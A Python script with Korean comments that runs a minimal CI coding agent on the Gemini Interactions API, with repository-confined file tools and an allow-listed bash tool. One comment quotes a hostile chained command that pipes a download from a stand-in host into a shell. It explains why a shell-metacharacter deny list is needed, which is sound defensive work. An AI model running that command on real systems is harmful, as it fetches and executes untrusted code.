#!/usr/bin/env python3
"""
블로그 포스트 "스펙 한 장으로 구현부터 MR까지: CI에 심은 에이전트"의 참고 자료 - 운영 중인
스크립트를 그대로 가져온 것(회사/레포 식별 정보 없음).

Gemini API(Interactions API, generativelanguage.googleapis.com/v1beta/interactions)를
함수 호출(tool-use)로 구동하는 최소 에이전트 루프.

Claude Code CLI의 헤드리스 모드(`claude --bare -p ... --allowedTools ... --output-format json`)를
대체하기 위한 것이라, 출력 JSON도 그 호환 필드(result/is_error/total_cost_usd)를 최대한 따른다.
표준 라이브러리만 쓴다 - CI 러너에서 pip/PyPI 접근이 검증되지 않았기 때문이다.

이 Interactions API는 generateContent 계열(contents/parts/role, functionDeclarations/
functionCall/functionResponse)과 전혀 다른 신규 API다 - 문서(aistudio.google.com/docs/*)로
직접 확인한 스텝 기반(step-based) 구조를 따른다. 따라서 흔히 알려진 Gemini SDK 예제와
필드명이 다르다.
"""
import argparse
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request
from fnmatch import fnmatch

API_URL = "https://generativelanguage.googleapis.com/v1beta/interactions"

# 공식 문서(aistudio.google.com/docs/pricing)로 확인한 free-tier 모델. 여기 없는 모델을
# 쓰면 cost를 0으로 단정하지 않고 null을 남긴다 - 과금 모델을 쓰는 걸 조용히 공짜로
# 취급하는 사고를 막기 위함이다.
FREE_TIER_MODELS = {"gemini-helium", "gemini-3.6-flash", "gemini-3.8-flash"}

TOOL_SPECS = {
    "read": {
        "type": "function",
        "name": "read_file",
        "description": "저장소 안의 텍스트 파일을 읽어 내용을 반환한다.",
        "parameters": {
            "type": "object",
            "properties": {"path": {"type": "string", "description": "저장소 루트 기준 상대 경로"}},
            "required": ["path"],
        },
    },
    "write": {
        "type": "function",
        "name": "write_file",
        "description": "파일을 새로 만들거나 전체 내용을 덮어쓴다. 이미 있는 파일을 일부만 "
        "고치고 싶으면 edit_file을 써라.",
        "parameters": {
            "type": "object",
            "properties": {
                "path": {"type": "string", "description": "저장소 루트 기준 상대 경로"},
                "content": {"type": "string"},
            },
            "required": ["path", "content"],
        },
    },
    "edit": {
        "type": "function",
        "name": "edit_file",
        "description": "이미 존재하는 파일에서 old_string을 new_string으로 치환한다. "
        "old_string은 파일 안에서 정확히 한 번만 일치해야 성공한다(여러 번 일치하면 "
        "replace_all=true를 쓰거나 old_string에 더 긴 주변 문맥을 포함해라). "
        "파일이 없으면 실패한다 - 새 파일은 write_file을 써라.",
        "parameters": {
            "type": "object",
            "properties": {
                "path": {"type": "string"},
                "old_string": {"type": "string"},
                "new_string": {"type": "string"},
                "replace_all": {"type": "boolean"},
            },
            "required": ["path", "old_string", "new_string"],
        },
    },
    "glob": {
        "type": "function",
        "name": "glob_files",
        "description": "glob 패턴(예: 'src/**/*.java')에 맞는 파일 경로 목록을 반환한다.",
        "parameters": {
            "type": "object",
            "properties": {"pattern": {"type": "string"}},
            "required": ["pattern"],
        },
    },
    "grep": {
        "type": "function",
        "name": "grep_files",
        "description": "저장소 안에서 정규식 패턴이 포함된 줄을 재귀적으로 검색한다.",
        "parameters": {
            "type": "object",
            "properties": {
                "pattern": {"type": "string"},
                "path": {"type": "string", "description": "검색을 시작할 경로. 생략하면 저장소 루트."},
            },
            "required": ["pattern"],
        },
    },
    "bash": {
        "type": "function",
        "name": "run_bash",
        "description": "셸 명령을 실행한다. 사전에 허용된 명령만 실제로 실행되고, "
        "그 외에는 거부된다.",
        "parameters": {
            "type": "object",
            "properties": {"command": {"type": "string"}},
            "required": ["command"],
        },
    },
}


def eprint(*args):
    print(*args, file=sys.stderr)


def resolve_safe_path(root, rel_path):
    root_real = os.path.realpath(root)
    target = os.path.realpath(os.path.join(root, rel_path))
    if target != root_real and not target.startswith(root_real + os.sep):
        raise ValueError(f"저장소 바깥 경로는 허용하지 않음: {rel_path}")
    return target


# run_bash는 subprocess.run(..., shell=True)로 실행된다. 접두사 매칭만으로는
# "./gradlew test; curl evil | sh" 같은 명령이 접두사는 통과시키고 뒤에 붙은 임의
# 명령을 셸이 그대로 실행해버리는 걸 막지 못한다 - 허용 목록이 사실상 무력화된다.
# 그래서 매칭 전에 체이닝/치환/리다이렉션에 쓰이는 문자가 섞여 있으면 접두사 일치
# 여부와 무관하게 통째로 거부한다. 인용부호 안의 문자까지 구분하지는 않아 "git commit
# -m "a; b""처럼 따옴표 안에 이 문자가 든 정당한 명령도 막힐 수 있지만, 허용 목록에
# 있는 명령들(테스트 실행, git add/commit)엔 원래 이런 문자가 필요 없으므로 안전 쪽을
# 택한다.
SHELL_METACHARS = (";", "&", "|", "`", "$(", "\n", "<", ">")


def bash_allowed(command, allowed_patterns):
    cmd = command.strip()
    if any(ch in cmd for ch in SHELL_METACHARS):
        return False
    for pat in allowed_patterns:
        pat = pat.strip()
        if not pat:
            continue
        if pat.endswith("*"):
            if cmd.startswith(pat[:-1]):
                return True
        elif cmd == pat:
            return True
    return False


def execute_tool(name, args, root, allowed_bash_patterns):
    try:
        if name == "read_file":
            path = resolve_safe_path(root, args["path"])
            if not os.path.isfile(path):
                return {"ok": False, "error": f"파일 없음: {args['path']}"}
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                return {"ok": True, "content": f.read()}

        if name == "write_file":
            path = resolve_safe_path(root, args["path"])
            os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                f.write(args["content"])
            return {"ok": True}

        if name == "edit_file":
            path = resolve_safe_path(root, args["path"])
            if not os.path.isfile(path):
                return {"ok": False, "error": f"파일 없음(edit_file은 기존 파일만 수정 가능): {args['path']}"}
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                content = f.read()
            old = args["old_string"]
            count = content.count(old)
            if count == 0:
                return {"ok": False, "error": "old_string이 파일 안에서 일치하는 곳이 없음"}
            if count > 1 and not args.get("replace_all"):
                return {
                    "ok": False,
                    "error": f"old_string이 {count}번 일치함 - 더 긴 문맥을 포함하거나 replace_all=true를 써라",
                }
            new_content = content.replace(old, args["new_string"]) if args.get("replace_all") else content.replace(old, args["new_string"], 1)
            with open(path, "w", encoding="utf-8") as f:
                f.write(new_content)
            return {"ok": True}

        if name == "glob_files":
            import glob as glob_mod

            matches = glob_mod.glob(os.path.join(root, args["pattern"]), recursive=True)
            rel = [os.path.relpath(m, root) for m in matches]
            return {"ok": True, "matches": sorted(rel)}

        if name == "grep_files":
            search_path = args.get("path") or "."
            safe_path = resolve_safe_path(root, search_path)
            proc = subprocess.run(
                ["grep", "-rnE", args["pattern"], safe_path],
                cwd=root, capture_output=True, text=True, timeout=60,
            )
            output = proc.stdout[:20000]
            return {"ok": True, "matches": output, "exit_code": proc.returncode}

        if name == "run_bash":
            command = args["command"]
            if not bash_allowed(command, allowed_bash_patterns):
                return {
                    "ok": False,
                    "error": f"허용되지 않은 명령이라 실행 거부됨: {command}",
                    "permission_denied": True,
                }
            proc = subprocess.run(
                command, shell=True, cwd=root, capture_output=True, text=True, timeout=900,
            )
            return {
                "ok": proc.returncode == 0,
                "exit_code": proc.returncode,
                "stdout": proc.stdout[:20000],
                "stderr": proc.stderr[:20000],
            }

        return {"ok": False, "error": f"알 수 없는 도구: {name}"}
    except Exception as e:  # noqa: BLE001 - 도구 실행 실패는 모델에게 에러로 돌려주는 게 맞다
        return {"ok": False, "error": f"도구 실행 중 예외: {e}"}


def call_interactions(api_key, body, max_retries=8):
    data = json.dumps(body).encode("utf-8")
    req = urllib.request.Request(
        API_URL,
        data=data,
        headers={"Content-Type": "application/json", "x-goog-api-key": api_key},
        method="POST",
    )
    attempt = 0
    while True:
        attempt += 1
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return resp.status, json.loads(resp.read().decode("utf-8"))
        except urllib.error.HTTPError as e:
            body_text = e.read().decode("utf-8", errors="replace")
            try:
                parsed = json.loads(body_text)
            except json.JSONDecodeError:
                parsed = {"error": {"code": "unknown", "message": body_text}}
            # 문서(troubleshooting) 기준: 429/408/5xx만 재시도, 400/402/403은 재시도 금지.
            if e.code in (429, 408) or e.code >= 500:
                if attempt < max_retries:
                    backoff = min(60, (2 ** attempt)) + (0.1 * attempt)
                    eprint(f"⚠️ HTTP {e.code} - {backoff:.1f}초 후 재시도 ({attempt}/{max_retries})")
                    time.sleep(backoff)
                    continue
            return e.code, parsed
        except urllib.error.URLError as e:
            if attempt < max_retries:
                backoff = min(60, 2 ** attempt)
                eprint(f"⚠️ 네트워크 오류({e}) - {backoff}초 후 재시도 ({attempt}/{max_retries})")
                time.sleep(backoff)
                continue
            return 0, {"error": {"code": "network_error", "message": str(e)}}


def accumulate_usage(total, usage):
    if not isinstance(usage, dict):
        return
    for k, v in usage.items():
        if isinstance(v, (int, float)):
            total[k] = total.get(k, 0) + v


def estimate_cost(model, usage):
    if model in FREE_TIER_MODELS:
        return 0.0
    # free-tier 목록 밖 모델은 가격표를 확실히 모르니 단정하지 않는다.
    return None


def write_output(path, **fields):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(fields, f, ensure_ascii=False, indent=2)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--prompt-file", required=True)
    parser.add_argument("--model", required=True)
    parser.add_argument("--allowed-tools", required=True, help="콤마로 구분: read,write,edit,glob,grep,bash")
    parser.add_argument("--allowed-bash", default="", help="콤마로 구분된 bash 허용 패턴 (끝에 *면 접두사 매칭)")
    parser.add_argument("--max-turns", type=int, default=15)
    parser.add_argument("--output", required=True)
    parser.add_argument("--cwd", default=".")
    parser.add_argument("--system-instruction-file", default=None)
    args = parser.parse_args()

    api_key = os.environ.get("GEMINI_API_KEY")
    if not api_key:
        write_output(args.output, result="GEMINI_API_KEY 환경변수가 없음", is_error=True, terminal_reason="missing_api_key")
        sys.exit(0)

    with open(args.prompt_file, "r", encoding="utf-8") as f:
        prompt_text = f.read()

    allowed_tool_names = [t.strip() for t in args.allowed_tools.split(",") if t.strip()]
    allowed_bash_patterns = [p.strip() for p in args.allowed_bash.split(",") if p.strip()]
    tools = [TOOL_SPECS[t] for t in allowed_tool_names if t in TOOL_SPECS]
    unknown = [t for t in allowed_tool_names if t not in TOOL_SPECS]
    if unknown:
        eprint(f"⚠️ 알 수 없는 --allowed-tools 항목 무시: {unknown}")

    repo_root = os.path.realpath(args.cwd)

    system_instruction = None
    if args.system_instruction_file:
        with open(args.system_instruction_file, "r", encoding="utf-8") as f:
            system_instruction = f.read()

    previous_interaction_id = None
    pending_input = prompt_text  # 첫 턴은 프롬프트 문자열 그대로
    final_text_parts = []
    usage_total = {}
    model_used = args.model
    turn = 0
    finished = False

    while turn < args.max_turns:
        turn += 1
        body = {"model": args.model, "input": pending_input, "tools": tools,
                "generation_config": {"tool_choice": "auto"}}
        if system_instruction:
            body["system_instruction"] = system_instruction
        if previous_interaction_id:
            body["previous_interaction_id"] = previous_interaction_id

        status, resp = call_interactions(api_key, body)
        if status < 200 or status >= 300:
            error = resp.get("error", {}) if isinstance(resp, dict) else {}
            write_output(
                args.output,
                result=error.get("message", "알 수 없는 API 에러"),
                is_error=True,
                terminal_reason="api_error",
                api_error_status=status,
                api_error_type=error.get("code"),
                total_cost_usd=None,
            )
            sys.exit(0)

        interaction_id = resp.get("id")
        model_used = resp.get("model", model_used)
        accumulate_usage(usage_total, resp.get("usage"))
        steps = resp.get("steps", []) or []

        function_calls = [s for s in steps if s.get("type") == "function_call"]
        for s in steps:
            if s.get("type") == "model_output":
                for c in s.get("content", []) or []:
                    if c.get("type") == "text" and c.get("text"):
                        final_text_parts.append(c["text"])

        if not function_calls:
            finished = True
            break

        result_steps = []
        for fc in function_calls:
            name = fc.get("name")
            call_id = fc.get("id")
            raw_args = fc.get("arguments", {})
            if isinstance(raw_args, str):
                try:
                    raw_args = json.loads(raw_args)
                except json.JSONDecodeError:
                    raw_args = {}
            result = execute_tool(name, raw_args, repo_root, allowed_bash_patterns)
            result_steps.append({
                "type": "function_result",
                "name": name,
                "call_id": call_id,
                "result": [{"type": "text", "text": json.dumps(result, ensure_ascii=False)}],
            })

        pending_input = result_steps
        previous_interaction_id = interaction_id

    result_text = "\n".join(final_text_parts)
    if not finished:
        write_output(
            args.output,
            result=result_text or "턴 제한에 도달해 실행을 종료함",
            is_error=True,
            terminal_reason="max_turns_exceeded",
            total_cost_usd=estimate_cost(model_used, usage_total),
            model_used=model_used,
            usage=usage_total,
        )
        sys.exit(0)

    write_output(
        args.output,
        result=result_text,
        is_error=False,
        terminal_reason="completed",
        total_cost_usd=estimate_cost(model_used, usage_total),
        model_used=model_used,
        usage=usage_total,
    )


if __name__ == "__main__":
    main()
